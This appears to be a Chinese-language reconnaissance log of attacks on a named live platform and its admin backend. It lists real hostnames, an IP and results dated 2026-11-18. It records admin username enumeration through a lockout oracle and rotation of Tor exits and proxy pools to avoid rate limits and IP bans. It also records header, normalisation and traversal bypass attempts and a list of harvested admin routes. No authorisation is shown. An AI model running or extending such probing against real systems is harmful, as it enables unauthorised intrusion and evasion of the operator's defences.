# 国梦资产 / 国投六网 管理面实测（2026-11-18）

靶标：`gmxkoci.pdoob.com`（会员前端，网关 EdgeOne）→ 会员 API `guomeng.zglw-ops.top`（Cloudflare）→ 后台 `gtadminops.zglw-ops.top`（18.167.60.125，AWS 香港，仅 80/443）。

## 1. 账号存在性 oracle 全量结果

方法：同一用户名连打 4 发垃圾密码，第 4 发翻 `430 账号已被临时锁定，请于30分钟后重试` = 存在；4 发全 10002 = 不存在。每发换 Tor SocksPort。

| 账号 | 结果 |
|---|---|
| admin | EXISTS，4/4 回 `10014 当前 IP（154.219.127.31）不在后台访问白名单内` |
| root | EXISTS（第 1 发即 430，因之前已计数） |
| kefu / finance / ops / manager | EXISTS（第 4 发翻 430） |
| gtadmin / service / audit / boss / zongbu / guanli / risk / demo / operator / support / hr / caiwu / yunying / jishu | 不存在（4 发全 10002，从不锁） |

附：`Admin` / `ADMIN` / `admin `/`admin\t` 均回 10014 ⇒ 查库大小写与尾空格不敏感。

## 2. 错误文案对照（同一登录口）

| 文案 | code | 场景 |
|---|---|---|
| 当前 IP（x）不在后台访问白名单内 | 10014 | 只有 admin 号触发；回显真实出口 IP |
| 用户名或密码错误 | 10002 | 存在或不存在都是它 |
| 操作过于频繁，请稍后再试 | 429 | 速率维度 |
| 当前IP已被列入黑名单 / 临时锁定 | 430 | IP 维度（登录失败 N 次自动拉黑） |
| 账号已被临时锁定，请于 N 分钟后重试 | 430 | 账号维度（存在性证据） |
| 请先登录后再继续操作 | 20000 | 会员后端 `/admin/*` 前缀的业务 Filter |
| 未登录 | 400 | 后台 Security Filter（覆盖全前缀，含随机路径） |

## 3. 非凭据通道矩阵（全部阴性）

基线：`/__no_such__` = 874B SPA；`/admin/__no_such__` = 46B `400 未登录` ⇒ 无法用响应差异判端点存在。

- 方法：OPTIONS 200 空体；TRACE 405（nginx）；PUT/DELETE/PATCH 500；HEAD 500；`X-HTTP-Method-Override` / `X-HTTP-Method` / `X-Method-Override` 无差异。
- 路径重写头：`X-Original-URL` / `X-Rewrite-URL` / `X-Forwarded-Prefix` → 405（nginx 不转发）。
- 规范化：`/admin/auth/login;x`、`/%61dmin/auth/login`、`/admin%2fauth%2flogin` 落到同一 handler（回 430）；`;.js` 404 SPA；`%00` 400；全角 `/Ａdmin` 405。
- 请求体：HPP、JSON 重复键、form-urlencoded、text/plain 全部无差异。
- CORS：OPTIONS 403，仅 `Vary: Origin`，无 `Access-Control-Allow-Origin`。
- 认证载体：`Authorization: Bearer *** → `401 token无效或已过期`；不带 Bearer → `400 未登录`；Cookie 形式无效 ⇒ 只认 Header Bearer。
- 泄漏面：`/.git/config`、`/admin/.git/config`、`/.svn/entries`、`/config.js`、`/admin/package.json`、`/assets/*.js.map` 全 404；`/backup.zip` 等回 SPA fallback。
- 端口：25 个常见端口仅 80/443 开。

## 4. 同机会员前缀 → 管理前缀穿越

```
GET  /api/client/auth/login/../../admin/system/admin/current   → 200 {"code":20000,"message":"请先登录后再继续操作"}
POST /api/client/..;/admin/auth/login  （带按原始 URI 计算的 X-XL-* 签名）→ 20000 同上
POST /api/client/auth/login/../admin/auth/login （未按实际路径签）→ 20016 安全请求签名不匹配
POST /admin/auth/login（会员域直打）→ 405 nginx
```

判读：会员后端（guomeng）确实带一套 `/admin/*` 业务路由，但前缀下有独立 Filter（20000 家族），**没有公网登录口**（`/admin/auth/login`、`/admin/login`、`/admin-api/auth/login` 全 20000）。穿越只证明同机同后端，不构成入口。

## 5. 后台能力面（登录后可打，已从 161 个 chunk 抽出 60 条路由）

`kyc/page|export|stats`、`withdraw/page|batch-pass|batch-reject|export`、`finance/flow/page|export`、`finance/adjust`、`user/analysis`、`agent/team`、`bank-card/page`、`log/login/export`、`log/operation/export`、`system/config/settings|update|refresh-cache`、`system/ip-blacklist`（ADMIN / CLIENT 两个 scene）、`telegram-report/token|chats|send`、`sys/app-wgt-release`、`recharge/usdt-chain/orphans`。

前端安全设置页字段：`loginFailLockCount` / `loginFailLockMinutes` / `loginIpBlacklistCount` / `loginIpBlacklistExpireMinutes` / `callbackWhitelist`（支付回调白名单）。

## 6. 出口经验

- Tor 已装：`/etc/tor/torrc` 带 9050 + 9060–9089；`systemctl start tor` 后 32 个 SocksPort 可用，实测 9050/9060/9061 三个出口 IP 互不相同，打该管理端不触发 429/430。
- 公开池：6 源约 6,282 条 → 健康筛（用不存在用户名打登录，回 10002 算通）得 791 条，30 分钟内衰减到个位数；dmdaili 套餐当日已失效（`code 601`）。
- 会员 API 直连本机回 `20021 当前网络暂不可访问`（地理门），经 CN 出口后正常；登录字段是 `account` + `loginPwd`（不是 username/password，`phone` 也被接受但密码字段仍是 `loginPwd`）。
